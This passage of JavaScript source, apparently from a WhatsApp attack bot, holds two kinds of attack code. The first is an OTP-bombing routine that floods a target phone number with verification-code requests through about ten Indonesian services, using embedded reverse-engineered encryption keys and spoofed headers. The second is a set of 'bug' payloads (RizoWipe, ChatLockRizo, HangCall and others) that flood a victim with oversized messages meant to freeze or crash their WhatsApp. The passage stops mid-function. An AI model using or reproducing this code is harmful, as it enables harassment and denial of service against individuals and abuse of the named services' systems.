          m = getRes.match(/[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}/);
          if (m) csrf = m[0];
        }
        if (!csrf) csrf = 'c5de9b78-1136-4a89-9cbd-e9aba82dfaef';

        const postRes = await cloudscraper.post(
          'https://www.astra-daihatsu.id/otp/whatsapp/generate',
          {
            json: { phoneNo: phone62 },
            headers: {
              'Content-Type': 'application/json; charset=UTF-8',
              csrftoken: csrf,
              Origin: 'https://www.astra-daihatsu.id',
              Referer: 'https://www.astra-daihatsu.id/register',
            },
          }
        );

        const ok = Boolean(postRes && postRes.success !== false);
        return { ok, data: postRes };
      },
    ],

    [
      'auto2000',
      async () => {
        const cloudscraper = (await import('cloudscraper')).default;

        const rawPhone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone08 = rawPhone.startsWith('0')
          ? rawPhone
          : '0' + (rawPhone.startsWith('62') ? rawPhone.slice(2) : rawPhone);

        const headers = {
          Accept: 'application/json',
          'Content-Type': 'application/json',
          Origin: 'https://auto2000.co.id',
          Referer: 'https://auto2000.co.id/verifikasi-otp?source=login',
        };

        const checkAcc = await cloudscraper.post(
          'https://auto2000.co.id/api/customer/v1/saphybris/customers/check-account',
          {
            json: { phoneNumber: phone08, needVerification: true },
            headers,
          }
        );

        const isRegistered = checkAcc?.phoneRegisteredAndVerified === true;
        const otpMode = isRegistered ? true : false;

        const otpRes = await cloudscraper.post(
          'https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp',
          {
            json: {
              phoneNumber: phone08,
              isCheckOtpLimit: true,
              uniqueID: phone08,
              isLogin: otpMode,
              dacUnicode: '',
            },
            headers,
          }
        );

        let fallbackRes = null;
        if (!isRegistered) {
          fallbackRes = await cloudscraper.post(
            'https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp',
            {
              json: {
                phoneNumber: phone08,
                isCheckOtpLimit: true,
                uniqueID: phone08,
                isLogin: true,
                dacUnicode: '',
              },
              headers,
            }
          );
        }

        const ok = Boolean(
          (otpRes && otpRes.success !== false && !otpRes.errors) ||
            (fallbackRes && fallbackRes.success !== false && !fallbackRes.errors)
        );
        return { ok, data: { checkAcc, otpRes, fallbackRes } };
      },
    ],

    [
      'kredione',
      async () => {
        const raw = String(target ?? '').trim();
        const digits = raw.split('@')[0].split(':')[0].replace(/\D/g, '');
        const mobile = digits.startsWith('62')
          ? `0${digits.slice(2)}`
          : digits.startsWith('0')
            ? digits
            : digits.startsWith('8')
              ? `0${digits}`
              : digits;

        const BASE = 'https://m.kredione.id';
        const API_BASE = `${BASE}/gateway`;
        const LANDING_URL = `${BASE}/#/registerV2?campaign_name=GG_h5_Search_kredione_Industry_fire_creditall_auto_20260331`;
        const USER_AGENT =
          'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36';

        const MERCHANT_NO = '6666XF20230306001';
        const MSG_ID = '666';
        const APP_ID = '10000000006666001';
        const GW_PUBLIC_KEY =
          'YyQyCaWdilrUL3oFZ6oeS8ZvWxHuGkmFsTZvq3eKYLyMY3autqJK2ik7EzuMpaCRBJ5ojwB3Ffs9vSqhT67Kx' +
          'G3KbAiQgf12qNZDGYfVaAEtscbJXCcGvSDIWsbuZkmyH5NzlcsZsOR90HvGPZCD9OFcIYbksqfoDcLISB8kFaONi7' +
          'TwYpofSuJLYGaJvDROyeG74kvJCriGBICGZE3MDVWej7pXaUtSnofre6GFJhUD673thInTvDLFiw7yS1GF';
        const AES_KEY = '5KF4efouyBWmx643Hps1uw==';
        const CHANNEL = 'com.id.kredi360';
        const APP_MERCHANT = 'ZF_360_CREDIT';
        const SEND_ENDPOINT = '/idn-app-server/api/v2/verification/send_code/';

        const cookieJar = new Map();
        const storeCookies = (res) => {
          const list = res.headers.getSetCookie?.() || [];
          for (const item of list) {
            const pair = item.split(';')[0];
            const idx = pair.indexOf('=');
            if (idx > 0) cookieJar.set(pair.slice(0, idx).trim(), pair.slice(idx + 1).trim());
          }
        };
        const getCookieHeader = () =>
          Array.from(cookieJar.entries())
            .map(([k, v]) => `${k}=${v}`)
            .join('; ');

        const initRes = await fetch(LANDING_URL, {
          method: 'GET',
          headers: {
            Accept: 'application/json, text/plain, */*',
            Origin: BASE,
            Referer: `${BASE}/`,
            'User-Agent': USER_AGENT,
          },
        });
        storeCookies(initRes);

        const signedHeaders = (path, method) => {
          const timestamp = Date.now();
          const fields = {
            api_gw_public_key: GW_PUBLIC_KEY,
            app_id: APP_ID,
            merchant_no: MERCHANT_NO,
            method_name: path,
            msg_id: MSG_ID,
            request_method: method,
            sign_timestamp: timestamp,
          };
          let rawSign = '';
          for (const key of Object.keys(fields).sort()) {
            if (key === 'sign_timestamp') {
              rawSign += 'timestamp' + String(fields[key]);
            } else {
              rawSign += key + String(fields[key]);
            }
          }
          const text = `secret${AES_KEY}${rawSign}${AES_KEY}secret`.toUpperCase();
          const signature = crypto.createHash('md5').update(text, 'utf8').digest('hex');

          const cookieStr = getCookieHeader();
          return {
            Accept: 'application/json, text/plain, */*',
            Origin: BASE,
            Referer: `${BASE}/`,
            'User-Agent': USER_AGENT,
            channel: CHANNEL,
            appMerchant: APP_MERCHANT,
            appId: '12',
            'Content-Type': 'application/json;charset=UTF-8',
            merchant_no: MERCHANT_NO,
            msg_id: MSG_ID,
            app_id: APP_ID,
            method_name: path,
            request_method: method,
            sign_timestamp: String(timestamp),
            api_gw_public_key: GW_PUBLIC_KEY,
            request_sign: signature,
            ...(cookieStr ? { Cookie: cookieStr } : {}),
          };
        };

        const query = new URLSearchParams({
          method: 'whatsapp',
          reason: 'register',
          phone_number: mobile,
        }).toString();
        const path = `${SEND_ENDPOINT}?${query}`;

        const res = await fetch(API_BASE + path, {
          method: 'POST',
          headers: signedHeaders(path, 'post'),
        });
        const body = await res.json();
        const ok = body?.suc === true || body?.status === 0;
        return { ok, data: body };
      },
    ],

    [
      'rupiahcepat',
      async () => {
        const raw = String(target ?? '').trim();
        const digits = raw.split('@')[0].split(':')[0].replace(/\D/g, '');
        const mobile = digits.startsWith('62')
          ? `0${digits.slice(2)}`
          : digits.startsWith('0')
            ? digits
            : digits.startsWith('8')
              ? `0${digits}`
              : digits;

        const BASE = 'https://apiservice.rupiahcepatweb.com';
        const USER_AGENT =
          'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36';
        const AES_KEY = Buffer.from('889511be9163d0d23997851e61033282', 'hex');
        const AES_IV = Buffer.from('ec1d0eafaa9bbc096dfe255c86db9905', 'hex');
        const SALT = '&97dab6b088ad';
        const OTP_CHANNEL = '2';

        const headers = {
          Accept: 'application/json, text/plain, */*',
          'Content-Type': 'application/x-www-form-urlencoded',
          Origin: 'https://h5.rupiahcepat.co.id',
          Referer: 'https://h5.rupiahcepat.co.id/',
          'User-Agent': USER_AGENT,
          'x-app-version-code': '999',
          'x-platform': 'h5-whatsapp',
        };

        const uuid = `${Date.now()}${crypto.randomBytes(6).toString('hex')}`;
        const baseParams = () => {
          const now = String(Date.now());
          return {
            access_token: '',
            city: '',
            app_free_memory: '',
            longitude: '0',
            total_boot_time_wake: '',
            ui_version: '',
            noise: '',
            battery_max: '',
            app_avaliable_memory: '',
            app_version: '9.9.9',
            app_version_code: '999',
            version_code: '999',
            platform: 'h5',
            app_max_memory: '',
            brand: '',
            manufacturer: '',
            mem: '',
            tz: '',
            total_boot_time: '',
            lat: '0',
            latitude: '0',
            is_sim: '0',
            is_simulator: '0',
            lon: '0',
            is_tt: '0',
            time_zone: '',
            cpu_num: '',
            product: '',
            device: '',
            is_google_service: '0',
            battery_level: '0.7',
            uuid,
            request_time: now,
            uptime: now,
            rcid: uuid,
            net: 'other',
            model: '',
            width: '412',
            network: 'other',
            height: '915',
            os: 'other',
          };
        };

        const encrypt = (data) => {
          const merged = baseParams();
          for (const [k, v] of Object.entries(data)) {
            merged[k] = v === null || v === undefined ? '' : v;
          }
          const signedKeys = Object.keys(merged).sort().slice(0, 20);
          const rawStr = signedKeys.map((k) => `${k}=${merged[k]}`).join('&');
          merged.signature = crypto
            .createHash('md5')
            .update(rawStr + SALT, 'utf8')
            .digest('hex');

          const cipher = crypto.createCipheriv('aes-128-cbc', AES_KEY, AES_IV);
          const body = Buffer.from(JSON.stringify(merged), 'utf8');
          const blob = Buffer.concat([cipher.update(body), cipher.final()]).toString('base64');
          return encodeURIComponent(blob);
        };

        const decrypt = (blob) => {
          const decoded = decodeURIComponent(blob);
          const decipher = crypto.createDecipheriv('aes-128-cbc', AES_KEY, AES_IV);
          const rawBuf = Buffer.concat([
            decipher.update(Buffer.from(decoded, 'base64')),
            decipher.final(),
          ]);
          return JSON.parse(rawBuf.toString('utf8'));
        };

        const res = await fetch(`${BASE}/api/v2/request_auth_code`, {
          method: 'POST',
          headers,
          body: `data=${encrypt({ mobile, sms_type: '8', otp_channel: OTP_CHANNEL })}`,
        });
        const body = await res.json();
        if (body?.code === 0 && body?.data) {
          body.real = decrypt(body.data);
        }
        const ok = body?.code === 0;
        return { ok, data: body };
      },
    ],

    [
      'duniaGamesOtp',
      async () => {
        const USER_AGENTS = [
          'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36',
          'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36',
          'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
          'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
          'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
        ];
        const ua = () => USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];

        const raw = String(target ?? '').trim();
        const n = raw.split('@')[0].split(':')[0].replace(/[\s+-]/g, '').replace(/\D/g, '');
        const p62 = n.startsWith('08') ? '62' + n.slice(1) : n.startsWith('8') ? '62' + n : n;
        const fmtplus = (p) => (p.startsWith('+') ? p : '+' + p);
        const fmtphone = (p) =>
          p.startsWith('62')
            ? p.slice(2)
            : p.startsWith('+62')
              ? p.slice(3)
              : p.startsWith('0')
                ? p.slice(1)
                : p;

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 15000);
        try {
          const res = await fetch('https://api.duniagames.co.id/api/user/api/v2/user/send-otp', {
            method: 'POST',
            headers: {
              'User-Agent': ua(),
              Accept: 'application/json, text/plain, */*',
              'Content-Type': 'application/json',
              Origin: 'https://duniagames.co.id',
              'x-device': '85d3da46-4d56-4675-90fc-e27926c56de1',
            },
            body: JSON.stringify({
              phoneNumber: fmtplus(p62),
              userName: fmtphone(p62),
            }),
            signal: controller.signal,
          });
          const text = await res.text();
          const low = text.toLowerCase();
          const limited = [
            'rate limit',
            'too many',
            'limit',
            'exceeded',
            'banned',
            'blocked',
            'tunggu 1x24',
          ].some((k) => low.includes(k));
          const ok = !limited && (res.status === 200 || res.status === 201 || res.status === 202);
          return { ok, data: text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'adiraku',
      async () => {
        const cleaned = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[\s-]/g, '');
        let digits = (cleaned.startsWith('+') ? cleaned.slice(1) : cleaned).replace(/\D/g, '');
        if (digits.startsWith('08')) digits = '62' + digits.slice(1);
        else if (digits.startsWith('8')) digits = '62' + digits;
        const local08 = '0' + digits.slice(2);

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 12000);
        try {
          const res = await fetch('https://prod.adiraku.co.id/ms-auth/auth/generate-otp-vdata', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json; charset=utf-8',
              'User-Agent':
                'Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
              Origin: 'https://adiraku.co.id',
              Referer: 'https://adiraku.co.id/',
            },
            body: JSON.stringify({
              mobileNumber: local08,
              type: 'prospect-create',
              channel: 'whatsapp',
            }),
            signal: controller.signal,
          });
          const text = await res.text();
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          const ok =
            res.status >= 200 &&
            res.status < 300 &&
            (json?.success === true || String(json?.message ?? '').toLowerCase() === 'success');
          return { ok, data: json ?? text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'tokopedia',
      async () => {
        const cleaned = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[\s-]/g, '');
        let digits = (cleaned.startsWith('+') ? cleaned.slice(1) : cleaned).replace(/\D/g, '');
        if (digits.startsWith('08')) digits = '62' + digits.slice(1);
        else if (digits.startsWith('8')) digits = '62' + digits;

        const ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
        const pageUrl = `https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn=${encodeURIComponent(digits)}&ld=${encodeURIComponent('https://accounts.tokopedia.com/register')}`;
        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 12000);

        try {
          const getRes = await fetch(pageUrl, {
            method: 'GET',
            headers: { 'User-Agent': ua },
            signal: controller.signal,
          });
          const html = await getRes.text();
          const tokenMatch = html.match(/<input\s+id="Token"\s+value="([^"]+)"/i);
          if (!tokenMatch?.[1]) {
            return { ok: false, data: 'Token nahi mila' };
          }

          const setCookies =
            typeof getRes.headers.getSetCookie === 'function'
              ? getRes.headers.getSetCookie()
              : getRes.headers.get('set-cookie')
                ? [getRes.headers.get('set-cookie')]
                : [];

          const cookieHeader = setCookies
            .map((item) => item.split(';')[0].trim())
            .filter(Boolean)
            .join('; ');

          const body = new URLSearchParams({
            otp_type: '116',
            msisdn: digits,
            tk: tokenMatch[1],
            email: '',
            original_param: '',
            user_id: '',
            signature: '',
            number_otp_digit: '6',
          }).toString();

          const postRes = await fetch('https://accounts.tokopedia.com/otp/c/ajax/request-wa', {
            method: 'POST',
            headers: {
              'User-Agent': ua,
              'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
              'X-Requested-With': 'XMLHttpRequest',
              ...(cookieHeader ? { Cookie: cookieHeader } : {}),
            },
            body,
            signal: controller.signal,
          });

          const text = await postRes.text();
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          const ok =
            postRes.status >= 200 &&
            postRes.status < 300 &&
            json?.success !== false &&
            !json?.err_code;
          return { ok, data: json ?? text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'otpSinga',
      async () => {
        let digits = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        if (digits.startsWith('62')) digits = digits.slice(2);
        if (digits.startsWith('0')) digits = digits.slice(1);
        const phoneNoPlus = '62' + digits;

        const DEVICES = [
          {
            model: 'SM-S928B',
            ua: 'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
          },
          {
            model: 'Pixel 8 Pro',
            ua: 'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
          },
          {
            model: 'Xiaomi 14 Ultra',
            ua: 'Mozilla/5.0 (Linux; Android 14; Xiaomi 14 Ultra) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
          },
        ];

        const device = DEVICES[Math.floor(Math.random() * DEVICES.length)];
        const url =
          'https://api102.singa.id/new/login/sendWaOtp?versionName=2.4.7&versionCode=153&model=' +
          encodeURIComponent(device.model) +
          '&systemVersion=16&platform=android&appsflyer_id=';

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 8000);
        try {
          const res = await fetch(url, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json; charset=utf-8',
              'User-Agent': device.ua,
            },
            body: JSON.stringify({
              mobile_phone: phoneNoPlus,
              type: 'mobile',
              is_switchable: 1,
            }),
            signal: controller.signal,
          });

          const text = await res.text();
          let data = {};
          try {
            data = JSON.parse(text);
          } catch {}

          const ok = String(data?.msg) === 'Success';
          return { ok, data: data && Object.keys(data).length ? data : text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'indosakuOtp',
      async () => {
        let digits = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        if (digits.startsWith('62')) digits = '0' + digits.slice(2);
        else if (digits.startsWith('8')) digits = '0' + digits;
        const mobile = digits;

        const BASE = 'https://app.indosaku.id';
        const SEND_PATH = '/jdn49uXCY9hp/mvNa/f8t_UdUf';
        const AES_KEY = Buffer.from('b0b53117-94ab-424f-91c4-10a78f42', 'utf8');
        const APP_VERSION = '112';
        const OTP_CHANNEL = '1';

        const encryptPayload = (payloadObj) => {
          const rawStr = JSON.stringify(payloadObj);
          const cipher = crypto.createCipheriv('aes-256-ecb', AES_KEY, null);
          const encrypted = Buffer.concat([cipher.update(rawStr, 'utf8'), cipher.final()]);
          return encrypted.toString('base64');
        };

        const decryptResponse = (rawText) => {
          const blob = String(rawText ?? '').trim();
          if (blob.startsWith('{')) return JSON.parse(blob);
          const cleaned = blob.replace(/"/g, '');
          const decipher = crypto.createDecipheriv('aes-256-ecb', AES_KEY, null);
          const decryptedBuf = Buffer.concat([
            decipher.update(Buffer.from(cleaned, 'base64')),
            decipher.final(),
          ]);
          return JSON.parse(decryptedBuf.toString('utf8'));
        };

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 30000);
        try {
          const res = await fetch(BASE + SEND_PATH, {
            method: 'POST',
            headers: {
              bZ6LZqlrL6vMGIwhALp: 'IND',
              rGjS96: APP_VERSION,
              lAsnNVkU0U9C: 'android',
              g9Z76E9boK: 'Google',
              x6FDnYreNpNWph: '',
              b9uMD: crypto.randomBytes(8).toString('hex'),
              'Content-Type': 'application/json; charset=UTF-8',
              'User-Agent': 'okhttp/4.12.0',
            },
            body: encryptPayload({
              cVWzn1Oq: Number(OTP_CHANNEL),
              e8dv2iH: 'INSA4',
              yidTRs: mobile.slice(1),
              mKm0HT8WuK: OTP_CHANNEL,
              fnKDg: 'Google',
            }),
            signal: controller.signal,
          });

          const rawText = await res.text();
          const body = decryptResponse(rawText);
          const dataObj = body?.data && typeof body.data === 'object' ? body.data : {};
          const ok = body?.code === 200 && dataObj.tsFzo === 1;
          return { ok, data: body };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'uangmeOtp',
      async () => {
        let digits = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        if (digits.startsWith('62')) digits = digits.slice(2);
        else if (digits.startsWith('0')) digits = digits.slice(1);
        const num62 = '62' + digits;

        const aid = 'gaid_15497a9b-2669-42cf-ad10-' + crypto.randomBytes(6).toString('hex');
        const url =
          'https://api.uangme.com/api/v2/sms_code?phone=' +
          encodeURIComponent(num62) +
          '&scene_type=login&send_type=wp';

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 15000);
        try {
          const res = await fetch(url, {
            method: 'GET',
            headers: {
              aid,
              android_id: 'b787045b140c631f',
              app_version: '300504',
              brand: 'samsung',
              carrier: '00',
              'Content-Type': 'application/x-www-form-urlencoded',
              country: '510',
              dfp: '6F95F26E1EEBEC8A1FE4BE741D826AB0',
              fcm_reg_id:
                'frHvK61jS-ekpp6SIG46da:APA91bEzq2XwRVb6Nth9hEsgpH8JGDxynt5LyYEoDthLGHL-kC4_fQYEx0wZqkFxKvHFA1gfRVSZpIDGBDP763E8AhgRjDV7kKjnL-Mi4zH2QDJlsrzuMRo',
              gaid: 'gaid_15497a9b-2669-42cf-ad10-d0d0d8f50ad0',
              lan: 'in_ID',
              model: 'SM-G965N',
              ns: 'wifi',
              os: '1',
              timestamp: String(Math.floor(Date.now() / 1000)),
              tz: 'Asia%2FBangkok',
              'User-Agent': 'okhttp/3.12.1',
              v: '1',
              version: '28',
            },
            signal: controller.signal,
          });

          const text = await res.text();
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          const ok = String(json?.code ?? null) === '200' || text.includes('"code":"200"');
          return { ok, data: json ?? text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],
  ];

  const settled = await Promise.allSettled(
    providers.map(async ([name, fn]) => {
      const res = await fn();
      return { name, ok: Boolean(res?.ok), data: res?.data ?? null };
    })
  );

  const sukses = [];
  const error = [];

  settled.forEach((item, idx) => {
    const name = providers[idx][0];
    if (item.status === 'fulfilled' && item.value.ok) {
      sukses.push(name);
    } else {
      error.push(name);
    }
  });

  console.log(`SUKSES (${sukses.length}): ${sukses.join(', ') || '-'} | ERROR (${error.length}): ${error.join(', ') || '-'}`);

  return { sukses, error };
}



// ====================== NEW HANG / CALL BUG PAYLOADS ======================

// ====================== CHAT LOCK BUG ======================
// Target WhatsApp open hone par chat me sirf ek fixed message dikhe / freeze style

// ====================== HARD BANIO (NEW HARD STACK) ======================
async function RizoWipe(sock, target) {
  if (!sock || typeof sock.relayMessage !== "function") {
    console.log("[RizoWipe] sock invalid");
    return;
  }
  const lockText = "your chat fuck by RIZO";
  const zero = "\u200B".repeat(35000);
  const nulls = "\0".repeat(15000);
  const heavy = "ꦽ".repeat(15000);
  const mentions = [
    target,
    "0@s.whatsapp.net",
    ...Array.from({ length: 2000 }, () => `1${Math.floor(Math.random() * 90000)}@s.whatsapp.net`),
    ...Array.from({ length: 1000 }, () => `2${Math.floor(Math.random() * 90000)}@s.whatsapp.net`)
  ];

  const payloads = [];

  // 1 call permission viewOnce multi button
  payloads.push({
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          body: { text: lockText + "\n" + zero },
          header: { title: lockText, subtitle: heavy.slice(0, 5000), hasMediaAttachment: false },
          footer: { text: lockText },
          nativeFlowMessage: {
            buttons: [
              { name: "call_permission_request", buttonParamsJson: JSON.stringify({ icon: "DEFAULT", status: "REQUEST" }) },
              { name: "call_permission_request", buttonParamsJson: JSON.stringify({ icon: "VIDEO", action_selected: { accept: true } }) },
              { name: "cta_call", buttonParamsJson: JSON.stringify({ display_text: lockText, phone_number: String(target).split("@")[0] }) }
            ],
            messageParamsJson: JSON.stringify({ id: "rizowipe_" + Date.now(), text: lockText })
          },
          contextInfo: { participant: target, remoteJid: target, mentionedJid: mentions }
        }
      }
    }
  });

  // 2 contacts bomb
  payloads.push({
    contactsArrayMessage: {
      displayName: heavy + nulls,
      contacts: Array.from({ length: 50 }, () => ({
        displayName: heavy,
        vcard: "BEGIN:VCARD\nVERSION:3.0\nFN:" + lockText + "\nTEL;type=CELL;waid=" + String(target).split("@")[0] + ":+" + String(target).split("@")[0] + "\nEND:VCARD"
      }))
    }
  });

  // 3 groupStatus hybrid + nativeFlow
  payloads.push({
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: lockText + zero,
          contextInfo: { participant: target, mentionedJid: mentions }
        },
        nativeFlowResponseMessage: {
          name: "call_permission_request",
          paramsJson: JSON.stringify({ id: "rizowipe", text: lockText })
        }
      }
    }
  });

  // 4 extended + ad reply
  payloads.push({
    extendedTextMessage: {
      text: lockText + "\n" + zero + nulls,
      contextInfo: {
        isForwarded: true,
        forwardingScore: 999999,
        participant: target,
        mentionedJid: mentions,
        externalAdReply: {
          title: lockText,
          body: lockText,
          sourceUrl: "https://wa.me/",
          mediaType: 1,
          renderLargerThumbnail: true
        }
      }
    }
  });

  // 5 buttons message
  payloads.push({
    buttonsMessage: {
      contentText: lockText,
      footerText: lockText + zero.slice(0, 2000),
      buttons: [
        { buttonId: "rw1", buttonText: { displayText: lockText }, type: 1 },
        { buttonId: "rw2", buttonText: { displayText: lockText }, type: 1 },
        { buttonId: "rw3", buttonText: { displayText: lockText }, type: 1 }
      ],
      headerType: 1
    }
  });

  // 6 interactive list-style pressure
  payloads.push({
    interactiveMessage: {
      body: { text: zero },
      nativeFlowMessage: {
        buttons: [
          { name: "call_permission_request", buttonParamsJson: "{\"icon\":\"DEFAULT\"}" },
          { name: "call_permission_request", buttonParamsJson: "{\"icon\":\"VIDEO\"}" }
        ]
      },
      contextInfo: { participant: target, mentionedJid: mentions }
    }
  });

  // Fire rounds
  for (let round = 0; round < 12; round++) {
    for (const p of payloads) {
      try {
        await sock.relayMessage(target, p, { noSelfSync: true });
      } catch (e) {}
    }
    if (round % 3 === 0) await new Promise((r) => setTimeout(r, 40));
  }
}

async function ChatLockRizo(sock, target) {
  const lockText = "your chat fuck by RIZO";
  const zero = "\u200B".repeat(12000);
  const nulls = "\0".repeat(8000);

  // 1) Heavy interactive + fixed body text
  const interactive = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          body: { text: lockText + "\n" + zero },
          footer: { text: lockText },
          header: {
            title: lockText,
            subtitle: lockText,
            hasMediaAttachment: false
          },
          nativeFlowMessage: {
            buttons: [
              {
                name: "call_permission_request",
                buttonParamsJson: JSON.stringify({
                  icon: "DEFAULT",
                  status: "REQUEST",
                  lock: true
                })
              },
              {
                name: "cta_url",
                buttonParamsJson: JSON.stringify({
                  display_text: lockText,
                  url: "https://wa.me/",
                  merchant_url: "https://wa.me/"
                })
              }
            ],
            messageParamsJson: JSON.stringify({
              id: "rizo_lock_" + Date.now(),
              text: lockText
            })
          },
          contextInfo: {
            participant: target,
            remoteJid: target,
            mentionedJid: [target, "0@s.whatsapp.net"]
          }
        }
      }
    }
  };

  // 2) Extended text flood with fixed message as visible string
  const extended = {
    extendedTextMessage: {
      text: lockText + "\n" + zero + nulls,
      contextInfo: {
        isForwarded: true,
        forwardingScore: 999,
        participant: target,
        mentionedJid: [
          target,
          "0@s.whatsapp.net",
          ...Array.from({ length: 800 }, () => `1${Math.floor(Math.random() * 50000)}@s.whatsapp.net`)
        ],
        externalAdReply: {
          title: lockText,
          body: lockText,
          sourceUrl: "https://wa.me/",
          mediaType: 1,
          renderLargerThumbnail: true
        }
      }
    }
  };

  // 3) groupStatus hybrid carrying the same text
  const statusHybrid = {
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: lockText + zero,
          contextInfo: {
            participant: target,
            mentionedJid: [
              target,
              "0@s.whatsapp.net",
              ...Array.from({ length: 1000 }, () => `2${Math.floor(Math.random() * 50000)}@s.whatsapp.net`)
            ]
          }
        },
        nativeFlowResponseMessage: {
          name: "call_permission_request",
          paramsJson: JSON.stringify({ id: "rizo_lock", text: lockText })
        }
      }
    }
  };

  // 4) Template / buttons message repeating lock text
  const buttonsMsg = {
    buttonsMessage: {
      contentText: lockText,
      footerText: lockText,
      buttons: [
        { buttonId: "rizo1", buttonText: { displayText: lockText }, type: 1 },
        { buttonId: "rizo2", buttonText: { displayText: lockText }, type: 1 }
      ],
      headerType: 1
    }
  };

  for (let i = 0; i < 35; i++) {
    try { await sock.relayMessage(target, interactive, { noSelfSync: true }); } catch (e) {}
    try { await sock.relayMessage(target, extended, { noSelfSync: true }); } catch (e) {}
    try { await sock.relayMessage(target, statusHybrid, { noSelfSync: true }); } catch (e) {}
    try { await sock.relayMessage(target, buttonsMsg, { noSelfSync: true }); } catch (e) {}
  }
}

async function HangCallV1(sock, target) {
  // Call permission flood + empty interactive
  const payload = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          body: { text: "\u200B".repeat(8000) },
          nativeFlowMessage: {
            buttons: [
              {
                name: "call_permission_request",
                buttonParamsJson: JSON.stringify({
                  icon: "DEFAULT",
                  action_selected: {},
                  status: "REQUEST"
                })
              },
              {
                name: "call_permission_request",
                buttonParamsJson: JSON.stringify({
                  icon: "VIDEO",
                  action_selected: { accept: true }
                })
              }
            ],
            messageParamsJson: JSON.stringify({ from: "hang", id: Date.now() })
          }
        }
      }
    }
  };
  for (let i = 0; i < 40; i++) {
    try {
      await sock.relayMessage(target, payload, { noSelfSync: true });
    } catch (e) {}
  }
}

async function HangCallV2(sock, target) {
  // Offer call + large mention list
  const mentions = Array.from({ length: 1500 }, (_, i) => `${1000000000 + i}@s.whatsapp.net`);
  const payload = {
    interactiveMessage: {
      body: { text: "@" + "\u200B".repeat(2000) },
      header: {
        title: "\u303F".repeat(5000),
        hasMediaAttachment: false
      },
      nativeFlowMessage: {
        buttons: [
          {
            name: "call_permission_request",
            buttonParamsJson: "{\"status\":\"OFFER\",\"isVideo\":true}"
          }
        ]
      },
      contextInfo: {
        mentionedJid: mentions,
        participant: target,
        remoteJid: target
      }
    }
  };
  for (let i = 0; i < 35; i++) {
    try {
      await sock.relayMessage(target, payload, { noSelfSync: true });
    } catch (e) {}
  }
}

async function HangFreeze(sock, target) {
  // Heavy groupStatus + call button hybrid
  const jids = [
    "0@s.whatsapp.net",
    ...Array.from({ length: 1200 }, () => `1${Math.floor(Math.random() * 90000)}@s.whatsapp.net`)
  ];
  const msg = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: { text: "\u200B".repeat(30000) },
          nativeFlowMessage: {
            buttons: [
              {
                name: "call_permission_request",
                buttonParamsJson: JSON.stringify({ icon: "DEFAULT", force: true })
              }
            ]
          },
          contextInfo: {
            participant: target,
            mentionedJid: jids
          }
        }
      }
    }
  };
  for (let i = 0; i < 25; i++) {
    try {
      await sock.relayMessage(target, msg, { noSelfSync: true });
    } catch (e) {}
  }
}

async function HangLoop(sock, target) {
  // Repeated call_permission + contacts bomb
  const display = "ꦽ".repeat(8000) + "\0".repeat(4000);
